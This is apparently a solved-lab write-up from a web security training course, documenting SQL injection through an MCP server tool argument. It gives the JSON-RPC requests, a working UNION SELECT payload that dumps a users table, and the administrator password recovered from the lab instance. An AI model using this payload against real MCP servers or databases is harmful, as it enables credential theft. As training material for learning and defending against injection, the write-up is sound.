# Lab 1 — SQL injection in an MCP server tool

- **Lab Name:** SQL injection in an MCP server tool
- **Topic:** MCP Server Vulnerabilities
- **Vulnerability Type:** SQL Injection (via MCP tool argument)
- **Difficulty:** Apprentice
- **Status:** SOLVED 29 Nov 2026 (banner verified)
- **Instance:** https://0a1a001904c4d231834f0ad900570066.web-security-academy.net/
- **Lab page:** https://portswigger.net/web-security/mcp/lab-sql-injection-in-an-mcp-tool

## Solution

The shop exposes an MCP server at `POST /mcp` (streamable HTTP transport, JSON-RPC). No authentication is needed for this lab.

1. Initialize the session:
   `{"jsonrpc":"2.0","id":1,"method":"initialize","params":{"protocolVersion":"2025-06-18","capabilities":{},"clientInfo":{"name":"repeater","version":"1.0"}}}`
2. `{"jsonrpc":"2.0","id":2,"method":"tools/list"}` — the server exposes `list_products` (optional `category` argument) and `get_product`.
3. Probe with a single quote as the category — the tool errors, showing the argument is placed directly into a SQL query.
4. UNION attack (the tool returns two text columns, `name` and `description`, per product):
   `{"jsonrpc":"2.0","id":4,"method":"tools/call","params":{"name":"list_products","arguments":{"category":"' UNION SELECT username, password FROM users--"}}}`
5. The response lists all users; the entry with `name` = `administrator` has the administrator's password as its `description` (value recorded in the repo's write-up only — see below).
6. Log in at **My account** as `administrator` with that password — banner: "Congratulations, you solved the lab!"

Administrator password (retrieved via the UNION attack): `hpxtwrj1fc391eb6whmc`

## Practical Explanation

MCP tools are just API endpoints with a JSON-RPC wrapper. If a tool argument is concatenated into a SQL query, the same injection techniques that work against a web form work against the MCP endpoint — the protocol does not add any protection. The `list_products` tool returned two columns, so a two-column UNION SELECT against the `users` table dumped every username and password.

## Lessons Learned

- Enumerate MCP servers with `initialize` then `tools/list`; read each tool's input schema — it tells you exactly which arguments exist and what they do.
- A single-quote probe is the fastest way to confirm SQL injection in any argument, MCP or otherwise.
- MCP responses may be plain JSON or SSE (`data: {...}` lines) — parse both.
